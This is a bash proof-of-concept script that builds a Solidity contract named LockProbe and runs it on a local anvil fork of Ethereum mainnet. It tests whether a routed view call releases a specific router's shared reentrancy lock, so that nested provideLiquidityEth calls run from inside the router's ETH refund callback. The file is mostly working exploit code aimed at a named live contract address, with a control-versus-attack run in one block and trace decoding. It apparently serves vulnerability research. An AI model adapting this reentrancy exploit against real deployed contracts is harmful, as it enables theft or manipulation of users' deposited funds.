#!/usr/bin/env bash
# s2u_router_lock_release_poc — does a routed VIEW selector release the router's shared
# reentrancy lock while a state-changing frame is still live?
#
#   _delegate:               functionDelegateCall -> _returnBackRemainingEth -> _nonReentrantAfter
#   _returnBackRemainingEth: if (balance > 0 && status == ENTERED) msg.sender.call{value:}("")
#   _nonReentrantAfter:      if (status == ENTERED) status = _NOT_ENTERED
#
# The ETH refund callback runs while status == ENTERED, so it is the one attacker-controlled
# frame that executes inside the router's lock. A routed VIEW branch never calls
# _nonReentrantBefore, so its _delegate sees ENTERED and resets it -> a state-changing
# selector called afterwards should execute with the lock free.
#
# A/B in ONE block (M-031 method): mode 2 = control (no view call first), mode 1 = attack
# (routed view call first), plus a standalone 0.05 ETH provide as the pricing reference.
#
# READ-ONLY: eth_call/eth_getStorageAt on a public endpoint + a local anvil fork.
# No transaction is ever sent to mainnet; only anvil_setBalance is used on the fork.
#
# usage: bash router-lock-release-probe.sh [pin_block]
set -u
export PATH="$HOME/.foundry/bin:$PATH"
PIN="${1:-26704467}"
FORK_RPC="${FORK_RPC:-https://ethereum-rpc.publicnode.com}"
WORK="${WORK:-/tmp/lockprobe}"
ROUTER=0x16d104009964e694761C0bf09d7Be49B7E3C26fd
STETH=0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84
IPSTETH=0xc40431b6C510AeB45Fbb5e21E40D49F12b0c1F0c

rm -rf "$WORK"; mkdir -p "$WORK/src"
cat > "$WORK/foundry.toml" <<'TOML'
[profile.default]
src = "src"
out = "out"
libs = []
solc_version = "0.8.26"
optimizer = false
TOML
cat > "$WORK/src/LockProbe.sol" <<'SOL'
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

/// @notice Acts only from inside the router's ETH refund callback.
/// `run` forwards msg.value - innerFund to the router, so the probe keeps `innerFund`
/// for the nested provides and no separate funding transfer (which would itself hit
/// receive()) is needed.
contract LockProbe {
    address constant ROUTER = 0x16d104009964e694761C0bf09d7Be49B7E3C26fd;
    address constant STETH  = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;

    uint8   public mode;        // 1 = routed view first, 2 = control (no view)
    uint256 public innerFund;
    uint256 public refundEth;
    uint256 public bodyRuns;
    bool    public reentered;
    bool    public viewOk;
    bool    public ok1;
    bool    public ok2;
    bytes   public ret1;
    bytes   public ret2;

    event Recv(uint256 amount, uint256 gasLeft, uint256 runNo);
    event ViewCall(bool ok, uint256 gasLeft);
    event Inner(uint256 idx, bool ok, uint256 gasLeft, bytes ret);

    function setMode(uint8 m) external { mode = m; }
    function setInnerFund(uint256 v) external { innerFund = v; }

    function run(address beneficiary, uint256 ethAmount) external payable {
        require(msg.value > innerFund, "fund");
        (bool ok, bytes memory r) = ROUTER.call{value: msg.value - innerFund}(
            abi.encodeWithSignature("provideLiquidityEth(address,uint256)", beneficiary, ethAmount));
        require(ok, string(r));
    }

    receive() external payable {
        refundEth += msg.value;
        bodyRuns++;
        emit Recv(msg.value, gasleft(), bodyRuns);
        if (reentered) return;
        reentered = true;
        if (mode == 1) {
            (viewOk, ) = ROUTER.call(abi.encodeWithSignature("getIpTokenExchangeRate(address)", STETH));
            emit ViewCall(viewOk, gasleft());
        }
        (ok1, ret1) = ROUTER.call{value: 0.04 ether}(
            abi.encodeWithSignature("provideLiquidityEth(address,uint256)", address(this), 0.04 ether));
        emit Inner(1, ok1, gasleft(), ret1);
        (ok2, ret2) = ROUTER.call{value: 0.01 ether}(
            abi.encodeWithSignature("provideLiquidityEth(address,uint256)", address(this), 0.01 ether));
        emit Inner(2, ok2, gasleft(), ret2);
        reentered = false;
    }
}
SOL

forge build --root "$WORK" >/dev/null 2>&1 || { echo "BUILD FAILED"; forge build --root "$WORK"; exit 1; }
BYTECODE=$(python3 -c "import json;print(json.load(open('$WORK/out/LockProbe.sol/LockProbe.json'))['bytecode']['object'])")

anvil --fork-url "$FORK_RPC" --fork-block-number "$PIN" --port 8545 --chain-id 1 \
      --code-size-limit 100000 > "$WORK/anvil.log" 2>&1 &
ANVIL_PID=$!
trap 'kill $ANVIL_PID 2>/dev/null' EXIT
RPC=http://127.0.0.1:8545
for i in $(seq 1 60); do cast chain-id --rpc-url $RPC >/dev/null 2>&1 && break; sleep 1; done

# M-027: anvil default accounts carry EIP-7702 delegation on a mainnet fork -> fresh keys.
newkey() { cast wallet new --json | python3 -c 'import json,sys;d=json.load(sys.stdin);print(d[0]["private_key"] if isinstance(d,list) else d["private_key"])'; }
K_DEPLOY=$(newkey); K_EOA1=$(newkey); K_EOA2=$(newkey); K_REF=$(newkey)
A_EOA1=$(cast wallet address --private-key "$K_EOA1")
A_EOA2=$(cast wallet address --private-key "$K_EOA2")
A_REF=$(cast wallet address --private-key "$K_REF")
for k in "$K_DEPLOY" "$K_EOA1" "$K_EOA2" "$K_REF"; do
  cast rpc anvil_setBalance "$(cast wallet address --private-key "$k")" 0x56BC75E2D63100000 --rpc-url $RPC >/dev/null
done

echo "== pin $(cast block-number --rpc-url $RPC) =="
echo "== router impl $(cast storage $ROUTER 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url $RPC) =="
echo "== reentrancyStatus before $(cast storage $ROUTER 1000004 --rpc-url $RPC) | paused(provideLiquidityEth)=$(cast call --rpc-url $RPC $ROUTER 'paused(bytes4)(uint256)' 0xf727e8e5) =="

deploy() {
  cast send --rpc-url $RPC --private-key "$K_DEPLOY" --json --create "$BYTECODE" \
    | python3 -c 'import json,sys;print(json.load(sys.stdin)["contractAddress"])'
}
P_CTRL=$(deploy); P_ATK=$(deploy)
cast send --rpc-url $RPC --private-key "$K_DEPLOY" $P_CTRL "setMode(uint8)" 2 >/dev/null
cast send --rpc-url $RPC --private-key "$K_DEPLOY" $P_ATK  "setMode(uint8)" 1 >/dev/null
cast send --rpc-url $RPC --private-key "$K_DEPLOY" $P_CTRL "setInnerFund(uint256)" 50000000000000000 >/dev/null
cast send --rpc-url $RPC --private-key "$K_DEPLOY" $P_ATK  "setInnerFund(uint256)" 50000000000000000 >/dev/null
echo "P_CTRL=$P_CTRL P_ATK=$P_ATK"

ip_before=$(cast call --rpc-url $RPC $IPSTETH "balanceOf(address)(uint256)" $P_ATK | awk '{print $1}')

# ---- one block: control, attack, standalone 0.05 ETH reference provide (M-031 method)
cast rpc evm_setAutomine false --rpc-url $RPC >/dev/null
TX_CTRL=$(cast send --rpc-url $RPC --private-key "$K_EOA1" --value 160000000000000000 \
            --gas-limit 5000000 --async $P_CTRL "run(address,uint256)" "$A_EOA1" 100000000000000000)
TX_ATK=$(cast send --rpc-url $RPC --private-key "$K_EOA2" --value 160000000000000000 \
            --gas-limit 5000000 --async $P_ATK "run(address,uint256)" "$A_EOA1" 100000000000000000)
TX_REF=$(cast send --rpc-url $RPC --private-key "$K_REF" --value 50000000000000000 \
            --gas-limit 5000000 --async $ROUTER "provideLiquidityEth(address,uint256)" "$A_REF" 50000000000000000)
cast rpc evm_mine --rpc-url $RPC >/dev/null
sleep 1

echo "== block $(cast block-number --rpc-url $RPC) =="
for n in CTRL ATK REF; do
  tx=$(eval echo \$TX_$n)
  echo "tx_$n $tx status=$(cast receipt --rpc-url $RPC $tx status) gasUsed=$(cast receipt --rpc-url $RPC $tx gasUsed)"
done

echo "== events (decoded) =="
T_RECV=$(cast keccak "Recv(uint256,uint256,uint256)")
T_VIEW=$(cast keccak "ViewCall(bool,uint256)")
T_INNER=$(cast keccak "Inner(uint256,bool,uint256,bytes)")
for n in CTRL ATK; do
  tx=$(eval echo \$TX_$n)
  echo "-- $n --"
  cast receipt --rpc-url $RPC $tx --json | T_RECV=$T_RECV T_VIEW=$T_VIEW T_INNER=$T_INNER python3 -c '
import json,sys,os
r=json.load(sys.stdin)
SIGS={os.environ["T_RECV"]:"Recv(uint256 amount,uint256 gasLeft,uint256 runNo)",
      os.environ["T_VIEW"]:"ViewCall(bool ok,uint256 gasLeft)",
      os.environ["T_INNER"]:"Inner(uint256 idx,bool ok,uint256 gasLeft,bytes ret)"}
for l in r["logs"]:
    t=l["topics"][0]
    if t in SIGS: print(" ",SIGS[t],"|",l["data"])
'
done

show() {
  echo "-- $1 --"
  for f in mode innerFund refundEth bodyRuns; do printf '  %-10s %s\n' "$f" "$(cast call --rpc-url $RPC $2 "$f()(uint256)")"; done
  for f in viewOk ok1 ok2; do printf '  %-10s %s\n' "$f" "$(cast call --rpc-url $RPC $2 "$f()(bool)")"; done
  echo "  ret1 $(cast call --rpc-url $RPC $2 'ret1()(bytes)')"
  echo "  ret2 $(cast call --rpc-url $RPC $2 'ret2()(bytes)')"
}
show CONTROL $P_CTRL
show ATTACK  $P_ATK

ip_after=$(cast call --rpc-url $RPC $IPSTETH "balanceOf(address)(uint256)" $P_ATK | awk '{print $1}')
echo "== ipstETH minted by the two nested provides (0.04+0.01 ETH) =="
echo "  attack probe: before=$ip_before after=$ip_after delta=$((ip_after - ip_before))"
echo "== same-block standalone 0.05 ETH provide (reference) =="
echo "  ref EOA $A_REF ipstETH=$(cast call --rpc-url $RPC $IPSTETH 'balanceOf(address)(uint256)' $A_REF | awk '{print $1}')"
echo "== reentrancyStatus after $(cast storage $ROUTER 1000004 --rpc-url $RPC) | router ETH $(cast balance --rpc-url $RPC $ROUTER) =="
echo "== probe ETH balances =="
echo "  ctrl=$(cast balance --rpc-url $RPC $P_CTRL) atk=$(cast balance --rpc-url $RPC $P_ATK)"
echo "== call trees (callTracer: frames that touch the router, or that revert) =="
cat > "$WORK/trace.py" <<'PY'
import json, sys
t = json.load(open(sys.argv[1]))
probe = sys.argv[2].lower()
def walk(n, d=0):
    inp = n.get("input", "") or ""
    to = (n.get("to") or "").lower()
    err = n.get("error", "")
    if d > 0 and (to.startswith("0x16d10400") or to == probe or err):
        print("  " * d, n.get("type"), (n.get("to") or "?")[:10], "sel=" + (inp[:10] or "0x"),
              "value=" + str(int(n.get("value", "0x0"), 16)), "gasUsed=" + str(n.get("gasUsed")),
              "err=" + err, "out=" + str(n.get("output"))[:50])
    for c in n.get("calls") or []:
        walk(c, d + 1)
walk(t)
PY
for n in CTRL ATK; do
  tx=$(eval echo \$TX_$n)
  echo "-- $n --"
  cast rpc debug_traceTransaction $tx '{"tracer":"callTracer"}' --rpc-url $RPC > "$WORK/trace-$n.json"
  probe=$(eval echo \$P_$n); python3 "$WORK/trace.py" "$WORK/trace-$n.json" "$probe"
done

echo "== control nested revert data =="
echo "  ret1=$(cast call --rpc-url $RPC $P_CTRL 'ret1()(bytes)')"
echo "  ret2=$(cast call --rpc-url $RPC $P_CTRL 'ret2()(bytes)')"
